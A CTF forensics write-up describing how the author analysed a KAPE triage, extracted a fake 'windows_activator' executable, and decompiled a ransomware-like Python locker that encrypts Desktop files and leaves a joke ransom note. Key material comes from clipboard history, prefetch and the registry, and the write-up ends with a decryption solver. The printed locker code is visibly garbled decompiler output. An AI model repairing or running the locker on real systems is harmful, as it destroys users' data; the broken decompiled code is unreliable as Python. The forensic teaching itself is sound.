
This is a really great task by my friend sn0_0wyy (sami jihn), and I really learned something new from it. I will highlight this in this writeup.


![Challenge Description](img/Pasted%20image%2020260420180328.png)
![Challenge Files](img/Pasted%20image%2020260420173722.png)

As you can see, we downloaded the handout and it is clearly a KAPE triage. If you want to read about it, here's a great video to start with: https://youtu.be/pZRrZAJif8Q?si=AbLCVUPrYKEPJ-Va

KAPE is a great triage tool created by the father of forensics (in my point of view), Eric Zimmerman. He also has other great tools for forensics investigation which I really recommend for beginners. Here's the link to his website: [Eric Zimmerman's tools](https://ericzimmerman.github.io/#!index.md). I will be using Magnet Axiom because it is like a collection of EZ tools and more.

I first did some manual research and found the flag (jad 3lik) - it is encrypted :) 
But it's a great start. I need to find the encryption script so I can reverse it and decrypt the flag.

![Encrypted Flag](img/Pasted%20image%2020260420182824.png)

I started with the downloads folder of the "someone" user (typical in forensics - someone always downloads something they shouldn't).

![Downloads Folder](img/Pasted%20image%2020260420183826.png)

:( windows_activator - so unsuspicious. I ran strings on it.

![Strings Output](img/Pasted%20image%2020260420184213.png)

There's a strong indicator that this executable is Python-based, so let's use [extremecoders-re/pyinstxtractor: PyInstaller Extractor](https://github.com/extremecoders-re/pyinstxtractor). PyInstaller Extractor is a Python script to extract the contents of a PyInstaller-generated executable file.

![PyInstaller Extraction](img/Pasted%20image%2020260420185013.png)

I noticed there is Python bytecode locker.pyc, so let's reverse it and see what's inside using https://pylingual.io/, and this is what I found: 
```python
# Decompiled with PyLingual (https://pylingual.io)

# Internal filename: 'locker.py'

# Bytecode version: 3.13.0rc3 (3571)

# Source timestamp: 1970-01-01 00:00:00 UTC (0)

  

import hashlib

import os

import pathlib

import re

from datetime import datetime, timezone

TARGET_SUBFOLDER = ''

UID_PATTERN = re.compile('^[A-Z0-9]{5}(?:-[A-Z0-9]{5}){4}$')

def normalize_uid(uid: str) -> str:

    return uid.strip().upper().replace(' ', '')

def derive_key(uid: str, exec_time: str, computer: str) -> bytes:

    # ***<module>.derive_key: Failure: Different bytecode

    material = f'{uid}|{exec_time}|{computer.upper()}'

    return hashlib.sha256(material.encode()) / hashlib.digest()

def keystream(key: bytes):

    counter = 0

    while True:

        ctr_bytes = counter.to_bytes(8, 'little', signed=False)

        yield hashlib.sha256(key + ctr_bytes).digest()

        counter += 1

def rotate_left(b: int, r: int) -> int:

    r &= 7

    return (b << r | b >> 8 - r) & 255

def rotate_right(b: int, r: int) -> int:

    r &= 7

    return (b >> r | b << 8 - r) & 255

def transform(data: bytes, key: bytes) -> bytes:

    # ***<module>.transform: Failure: Different control flow

    ks, out = (bytearray(), keystream(key))

    offset = 0

    block_index = 0

    if offset < len(data):

        stream = next(ks)

        take, rot = (block_index % 7 + 1, min(len(stream), len(data) - offset))

        chunk = data[offset:offset + take]

        for i, b in enumerate(chunk):

            out.append(rotate_right(b ^ stream[i], rot)) if block_index % 2 == 0 else out.append(rotate_left(b ^ stream[i], rot))

        offset += take

        block_index += 1

    return bytes(out)

def encrypt_file(path: pathlib.Path, key: bytes):

    plain = path.read_bytes()

    cipher = transform(plain, key)

    enc_path = path.with_suffix(path.suffix + '.enc')

    enc_path.write_bytes(cipher)

    try:

        path.unlink()

    except Exception:

        pass

    return enc_path

def get_desktop_dir() -> pathlib.Path:

    user_profile = os.environ.get('USERPROFILE')

    return (pathlib.Path(user_profile) if user_profile else pathlib.Path.home()) / 'Desktop'

def main():

    # ***<module>.main: Failure: Compilation Error

    desktop, exec_time = (str(int(datetime.now(timezone.utc).timestamp())), get_desktop_dir())

    target_dir = desktop / TARGET_SUBFOLDER

    user_uid = input('Enter activation code: ').strip()

    uid = normalize_uid(user_uid)

    if not UID_PATTERN.fullmatch(uid):

        return None

    else:

        computer = os.environ.get('COMPUTERNAME')

        if not computer:

            material = f'{uid}|{exec_time}|{computer.upper() / None}'

        else:

            key = hashlib.sha256(material.encode()) / hashlib.digest()

            targets = None if not target_dir.exists() else list(target_dir.rglob('*'))

                if not targets:

                    return None

                else:

                    for p in targets:

                        if p.is_file() and (not p.name.endswith('.enc')):

                                _ = encrypt_file(p, key)

                    note_content = '============================================\n\n🔒 OOPS! YOUR FILES HAVE BEEN ENCRYPTED 🔒\n\n==========================================\n\nHey there, poor unfortunate computer user.\n\nTo recover your precious data, I, your friendly neighborhood attacker, have some **special requests**:\n\n1️⃣ 2 Godzillas  from TheHood\n\n2️⃣ Or alternatively, 1 “Death Box” (don’t ask what’s inside)\n\nOnce I get these items, I will happily provide: ✔ A decryption tool\n\n**Important Rules:**\n\n• Do not rename encrypted files\n\n• Do not try random decryptors from the internet\n\n\nIf you ignore this note… well, your files will remain encrypted, and I will be *sad because I love Godzilla Sandwiches*.\n\nGood luck, brave user!\n\n— WindowsActivists Recovery Department 🍔'

                    note_path = desktop / 'note.txt'

                    note_path.write_text(note_content)

if __name__ == '__main__':

    main()
```

The script needs 3 variables to work: `computer_name`, `uid`, and `exec_time`.  
We can get the exec time from the prefetch, computer name from the `software` registry, but where can I get the uid? This is where the description comes into play.

The description hinted at something happening in Discord, so I went directly to the communication section to inspect the Discord messages after ingesting the data in Magnet Axiom.

![Discord Messages](img/Pasted%20image%2020260420180557.png)

The activator is the uid since this is the only variable that requires user input, but it was deleted. Luckily, the user had copied it. But I didn't know where to look for it. This is where Magnet shines - I searched for "copy" and found something interesting in the Windows timeline activity database, ActivitiesCache.db. The `ActivitiesCache.db` is a local SQLite database file used by Windows (10 and 11) to track user activity for the Timeline feature and cross-device synchronization. It typically stores up to 30 days of data, including opened files, launched applications, and browsed websites, and most importantly, it stores the clipboard history. I liked this part because it's the first time I've encountered this forensics artifact. +1 for the author!

![Windows Timeline Activity](img/Pasted%20image%2020260420193250.png)
![Activity Operation](img/Pasted%20image%2020260420195334.png)

We found our uid in the ActivityOperation table under the clipboardPayload. We only need to decode it from base64.

![Base64 Decode](img/Pasted%20image%2020260420195926.png)

Now let's find the computer name. I used Magnet's filter to search for it, and as you can see, it was collected from the Software registry.

![Computer Name](img/Pasted%20image%2020260420200447.png)

All that's left now is the exec_time. Let's check the prefetch.

![Prefetch](img/Pasted%20image%2020260420201622.png)

You can find the exec time in UTC: 3/6/2026 9:34:12, so let's convert it.

![Time Conversion](img/Pasted%20image%2020260420202320.png)

Now that we have the three variables, we have to fix the recovered Python code that we got from Pylingual. And honestly, without AI, everyone got stuck fixing the Python code even though it wasn't hard code and was only 60 lines (I guess it's a reality check and our coding skills are getting rusty with AI). So the author sent the solver to players who had reached this stage and recovered the three variables. 
```python 
import hashlib
import pathlib
import re

UID_PATTERN = re.compile(r"^[A-Z0-9]{5}(?:-[A-Z0-9]{5}){4}$")

def normalize_uid(uid: str) -> str:
    return uid.strip().upper().replace(" ", "")

def derive_key(uid: str, exec_time: str, computer: str) -> bytes:
    material = f"{uid}|{exec_time}|{computer.upper()}"
    return hashlib.sha256(material.encode()).digest()

def keystream(key: bytes):
    counter = 0
    while True:
        ctr_bytes = counter.to_bytes(8, "little", signed=False)
        yield hashlib.sha256(key + ctr_bytes).digest()
        counter += 1

def rotate_left(b: int, r: int) -> int:
    r &= 7
    return ((b << r) | (b >> (8 - r))) & 0xFF

def rotate_right(b: int, r: int) -> int:
    r &= 7
    return ((b >> r) | (b << (8 - r))) & 0xFF

def decrypt(data: bytes, key: bytes) -> bytes:
    out = bytearray()
    ks = keystream(key)
    offset = 0
    block_index = 0
    while offset < len(data):
        stream = next(ks)
        rot = (block_index % 7) + 1
        take = min(len(stream), len(data) - offset)
        chunk = data[offset:offset + take]
        for i, b in enumerate(chunk):
            if block_index % 2 == 0:
                out.append(rotate_left(b, rot) ^ stream[i])
            else:
                out.append(rotate_right(b, rot) ^ stream[i])
        offset += take
        block_index += 1
    return bytes(out)

# 🔥 ONLY CURRENT DIRECTORY
cwd = pathlib.Path.cwd()
enc_file = cwd / "flag.png.enc"
output_file = cwd / "flag.png"

if not enc_file.exists():
    print("[!] flag.png.enc not found in current directory")
    exit()

# 🔑 Load key material
timestamp_path = cwd / "timestamp.txt"

if timestamp_path.exists():
    material = timestamp_path.read_text().strip()
    uid, exec_time_str, computer = material.split('|')
    exec_time = int(exec_time_str)
    print(f"[+] Using timestamp.txt → {uid} | {exec_time} | {computer}")
else:
    print("[!] timestamp.txt not found, using fallback values")
    uid = "FJH38-9JK23-3T3YT-3R4FJ-BJQBF"
    exec_time = 1772832840
    computer = "DESKTOP-6F1LGKO"

PNG_SIGNATURE = b'\x89PNG\r\n\x1a\n'

cipher = enc_file.read_bytes()

# 🔍 brute exec_time (same logic)
for i in range(-10, 10):
    key = derive_key(uid, str(exec_time + i), computer)
    plain = decrypt(cipher, key)

    if plain.startswith(PNG_SIGNATURE):
        print(f"[+] Correct exec_time: {exec_time + i}")
        output_file.write_bytes(plain)
        print(f"[+] Decrypted → {output_file}")
        break
else:
    print("[!] No valid key found")
```
After running the script, we got our flag!

![Flag](img/Pasted%20image%2020260420204157.png)
